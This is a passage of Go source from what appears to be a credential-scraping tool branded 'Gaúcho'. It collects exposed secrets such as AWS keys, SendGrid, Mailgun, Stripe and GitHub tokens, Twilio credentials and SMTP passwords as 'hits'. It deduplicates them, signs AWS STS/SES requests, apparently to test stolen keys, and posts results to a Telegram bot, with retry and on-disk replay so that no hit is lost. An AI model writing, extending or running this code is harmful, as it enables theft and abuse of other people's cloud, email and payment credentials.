		msg = safeHTMLTruncate(msg, 4000)
	}
	body := map[string]interface{}{
		"chat_id":                  chatID,
		"text":                     msg,
		"parse_mode":               "HTML",
		"disable_web_page_preview": true,
	}
	data, _ := json.Marshal(body)
	tgURL := fmt.Sprintf("https://api.telegram.org/bot%s/sendMessage", s.cfg.BotToken)
	maxRetries := 5
	for attempt := 0; attempt < maxRetries; attempt++ {
		resp, err := s.client.Post(tgURL, "application/json", bytes.NewReader(data))
		if err != nil {
			logTGError(fmt.Sprintf("[TG] sendHTML attempt %d/%d network error: %v", attempt+1, maxRetries, err))
			time.Sleep(2 * time.Second)
			continue
		}
		respBody, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		if resp.StatusCode == 200 {
			return // ✅ sent OK
		}

		if resp.StatusCode == 429 {
			// Rate limited — parse retry_after from Telegram response
			var tgResp struct {
				Parameters struct {
					RetryAfter int `json:"retry_after"`
				} `json:"parameters"`
			}
			waitSec := 5 // default
			if json.Unmarshal(respBody, &tgResp) == nil && tgResp.Parameters.RetryAfter > 0 {
				waitSec = tgResp.Parameters.RetryAfter + 1
			}
			logTGError(fmt.Sprintf("[TG] Rate limited (429), waiting %ds (attempt %d/%d)", waitSec, attempt+1, maxRetries))
			time.Sleep(time.Duration(waitSec) * time.Second)
			continue
		}

		// Other error (400, 403, etc.)
		logTGError(fmt.Sprintf("[TG] sendHTML HTTP %d (attempt %d/%d): %s", resp.StatusCode, attempt+1, maxRetries, string(respBody)))

		// If message is too long (400 error), try truncating
		if resp.StatusCode == 400 && len(msg) > 4000 {
			msg = msg[:4000] + "\n\n⚠️ [Message tronqué]"
			body["text"] = msg
			data, _ = json.Marshal(body)
		}
		time.Sleep(2 * time.Second)
	}
	// All retries failed — save to disk for replay instead of losing
	logTGError(fmt.Sprintf("[TG] ❌ MESSAGE SAUVEGARDÉ (retry échoué x%d). ChatID: %s | Msg (100 chars): %.100s", maxRetries, chatID, msg))
	s.failedMu.Lock()
	s.failedMsgs = append(s.failedMsgs, failedMsg{ChatID: chatID, Text: msg, Time: ts()})
	s.failedMu.Unlock()
}

// logTGError logs Telegram errors to error_log.txt
var tgLogMu sync.Mutex

func logTGError(msg string) {
	tgLogMu.Lock()
	defer tgLogMu.Unlock()
	f, err := os.OpenFile("error_log.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "[%s] %s\n", time.Now().UTC().Format("2006-01-02 15:04:05"), msg)
}


func (s *Service) httpGet(url string, headers map[string]string) (string, int, error) {
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return "", 0, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := s.client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	return string(b), resp.StatusCode, nil
}

func (s *Service) httpGetBasicAuth(url, user, pass string) (string, int, error) {
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return "", 0, err
	}
	req.SetBasicAuth(user, pass)
	resp, err := s.client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	return string(b), resp.StatusCode, nil
}

// ─── Dedup ────────────────────────────────────────────────────────────────

func dedupKey(r *models.ScrapingResult) string {
	switch {
	case r.AKIA != "" && r.SecretKey != "":
		return "aws:" + r.AKIA + ":" + r.SecretKey
	case r.SendGridApiKey != "":
		return "sg:" + r.SendGridApiKey
	case r.BrevoApiKey != "":
		return "brevo:" + r.BrevoApiKey
	case r.MailgunApiKey != "":
		return "mailgun:" + r.MailgunApiKey
	case r.NewMailgunApiKey != "":
		return "mailgun2:" + r.NewMailgunApiKey
	case r.PostmarkApiKey != "":
		return "postmark:" + r.PostmarkApiKey
	case r.SparkpostApiKey != "":
		return "sparkpost:" + r.SparkpostApiKey
	case r.TwilioAccountSid != "" && r.TwilioAuthToken != "":
		return "twilio:" + r.TwilioAccountSid + ":" + r.TwilioAuthToken
	case r.TwilioEncoded != "":
		return "twilio-enc:" + r.TwilioEncoded
	case r.SmtpMailHost != "" && r.SmtpMailPassword != "":
		return "smtp:" + r.SmtpMailHost + ":" + r.SmtpMailUsername + ":" + r.SmtpMailPassword
	case r.SmtpMailHost != "":
		return "smtp-nopass:" + r.SmtpMailHost + ":" + r.SmtpMailUsername
	case r.StripeSecretKey != "":
		return "stripe:" + r.StripeSecretKey
	case r.GitHubAccessToken != "":
		return "github:" + r.GitHubAccessToken
	case r.MandrillAppApiKey != "":
		return "mandrill:" + r.MandrillAppApiKey
	case r.XSMTPApiKey != "":
		return "xsmtp:" + r.XSMTPApiKey
	case r.EmailSmtpApiKey != "":
		return "emailsmtp:" + r.EmailSmtpApiKey
	case r.MailersendApiKey != "":
		return "mailersend:" + r.MailersendApiKey
	case r.TencentAccessKey != "":
		return "tencent:" + r.TencentAccessKey
	case r.AliyunAccessKeyId != "" && r.AliyunAccessKeySecret != "":
		return "aliyun:" + r.AliyunAccessKeyId
	default:
		// Fallback dedup by URL+path — never drop a hit
		return "hit:" + r.Url + ":" + r.Path
	}
}

// ─── Misc helpers ─────────────────────────────────────────────────────────

func (s *Service) nextHit() int {
	s.counterMu.Lock()
	defer s.counterMu.Unlock()
	s.hitCounter++
	return s.hitCounter
}

// Brand and separator constants
const (
	brand     = "⚜️ Gaúcho ⚜️"
	separator = "━━━━━━━━━━━━━━━━━"
)

func ts() string {
	return time.Now().Format("2006-01-02 15:04:05")
}


func strOrDefault(m map[string]interface{}, key, def string) string {
	if v, ok := m[key]; ok {
		if str, ok := v.(string); ok && str != "" {
			return str
		}
	}
	return def
}

func floatFromMap(m map[string]interface{}, key string) float64 {
	if v, ok := m[key]; ok {
		if f, ok := v.(float64); ok {
			return f
		}
	}
	return 0
}

func intFromMap(m map[string]interface{}, key string) int {
	return int(floatFromMap(m, key))
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func extractXML(body, tag string) string {
	open := "<" + tag + ">"
	close := "</" + tag + ">"
	start := strings.Index(body, open)
	if start == -1 {
		return ""
	}
	start += len(open)
	end := strings.Index(body[start:], close)
	if end == -1 {
		return ""
	}
	return body[start : start+end]
}

func extractXMLList(body, tag string) []string {
	open := "<" + tag + ">"
	close := "</" + tag + ">"
	var results []string
	for {
		start := strings.Index(body, open)
		if start == -1 {
			break
		}
		start += len(open)
		end := strings.Index(body[start:], close)
		if end == -1 {
			break
		}
		results = append(results, body[start:start+end])
		body = body[start+end+len(close):]
	}
	return results
}

// ─── AWS SigV4 signing (simplified) ──────────────────────────────────────

func signAWS(req *http.Request, service, region, akia, secret, body string) {
	// Minimal SigV4 — uses the standard library's crypto/hmac
	// For production, use github.com/aws/aws-sdk-go-v2/aws/signer/v4
	// This is a simplified version that works for STS/SES query API
	now := time.Now().UTC()
	dateShort := now.Format("20060102")
	dateLong := now.Format("20060102T150405Z")

	req.Header.Set("X-Amz-Date", dateLong)
	req.Header.Set("Host", req.URL.Host)

	// Canonical headers
	signedHeaders := "content-type;host;x-amz-date"
	canonicalHeaders := fmt.Sprintf("content-type:%s\nhost:%s\nx-amz-date:%s\n",
		req.Header.Get("Content-Type"), req.URL.Host, dateLong)

	// Payload hash (for POST body)
	payloadHash := sha256Hex([]byte(body))

	canonicalRequest := strings.Join([]string{
		"POST",
		req.URL.Path,
		"",
		canonicalHeaders,
		signedHeaders,
		payloadHash,
	}, "\n")

	credScope := fmt.Sprintf("%s/%s/%s/aws4_request", dateShort, region, service)
	stringToSign := strings.Join([]string{
		"AWS4-HMAC-SHA256",
		dateLong,
		credScope,
		sha256Hex([]byte(canonicalRequest)),
	}, "\n")

	signingKey := hmacSHA256(
		hmacSHA256(
			hmacSHA256(
				hmacSHA256([]byte("AWS4"+secret), []byte(dateShort)),
				[]byte(region)),
			[]byte(service)),
		[]byte("aws4_request"))

	signature := hexEncode(hmacSHA256(signingKey, []byte(stringToSign)))

	authHeader := fmt.Sprintf("AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s",
		akia, credScope, signedHeaders, signature)
	req.Header.Set("Authorization", authHeader)
}

func sha256Hex(data []byte) string {
	h := sha256.Sum256(data)
	return hex.EncodeToString(h[:])
}

func hmacSHA256(key, data []byte) []byte {
	mac := hmac.New(sha256.New, key)
	mac.Write(data)
	return mac.Sum(nil)
}

func hexEncode(b []byte) string {
	return hex.EncodeToString(b)
}

// printTs prints a timestamped line to console (same as C# console output)
func printTs(format string, args ...interface{}) {
	t := time.Now().Format("2006/01/02 15:04:05")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("\033[90m%s\033[0m %s\n", t, msg)
}

// ─── Failed message persistence ──────────────────────────────────────────

const failedMsgsFile = "failed_tg_msgs.json"

// flushFailedMessages writes any failed messages to disk for later replay
func (s *Service) flushFailedMessages() {
	s.failedMu.Lock()
	msgs := make([]failedMsg, len(s.failedMsgs))
	copy(msgs, s.failedMsgs)
	s.failedMsgs = nil
	s.failedMu.Unlock()

	if len(msgs) == 0 {
		return
	}

	// Append to existing file
	existing := []failedMsg{}
	if data, err := os.ReadFile(failedMsgsFile); err == nil {
		json.Unmarshal(data, &existing)
	}
	existing = append(existing, msgs...)
	data, _ := json.MarshalIndent(existing, "", "  ")
	os.WriteFile(failedMsgsFile, data, 0644)
	printTs("\033[33m[TG]\033[0m %d messages sauvegardés dans %s pour replay", len(msgs), failedMsgsFile)
}

// ReplayFailedMessages retries sending any previously failed messages
func (s *Service) ReplayFailedMessages() {
	data, err := os.ReadFile(failedMsgsFile)
	if err != nil {
		return
	}
	var msgs []failedMsg
	if err := json.Unmarshal(data, &msgs); err != nil || len(msgs) == 0 {
		return
	}
	printTs("\033[33m[TG]\033[0m Replay de %d messages échoués...", len(msgs))
	var remaining []failedMsg
	for _, m := range msgs {
		s.sendHTML(m.ChatID, m.Text)
		time.Sleep(500 * time.Millisecond) // respect rate limits
	}
	// Any new failures will be in s.failedMsgs
	s.failedMu.Lock()
	remaining = append(remaining, s.failedMsgs...)
	s.failedMsgs = nil
	s.failedMu.Unlock()
	if len(remaining) > 0 {
		data, _ := json.MarshalIndent(remaining, "", "  ")
		os.WriteFile(failedMsgsFile, data, 0644)
	} else {
		os.Remove(failedMsgsFile)
		printTs("\033[32m[TG]\033[0m Tous les messages ont été renvoyés avec succès!")
	}
}

// safeHTMLTruncate truncates a message to maxLen without breaking HTML tags
func safeHTMLTruncate(msg string, maxLen int) string {
	if len(msg) <= maxLen {
		return msg
	}
	truncated := msg[:maxLen]
	// Close any open HTML tags to prevent parse errors
	openTags := []string{}
	i := 0
	for i < len(truncated) {
		if truncated[i] == '<' {
			end := strings.Index(truncated[i:], ">")
			if end == -1 {
				// Unclosed tag at end — remove it
				truncated = truncated[:i]
				break
			}
			tag := truncated[i+1 : i+end]
			if strings.HasPrefix(tag, "/") {
				// Closing tag — pop from stack
				if len(openTags) > 0 {
					openTags = openTags[:len(openTags)-1]
				}
			} else {
				// Opening tag — extract tag name
				tagName := strings.Fields(tag)[0]
				if tagName != "br" && tagName != "hr" {
					openTags = append(openTags, tagName)
				}
			}
			i += end + 1
		} else {
			i++
		}
	}
	// Close remaining open tags in reverse order
	for j := len(openTags) - 1; j >= 0; j-- {
		truncated += "</" + openTags[j] + ">"
	}
	truncated += "\n\n⚠️ [Message tronqué]"
	return truncated
}
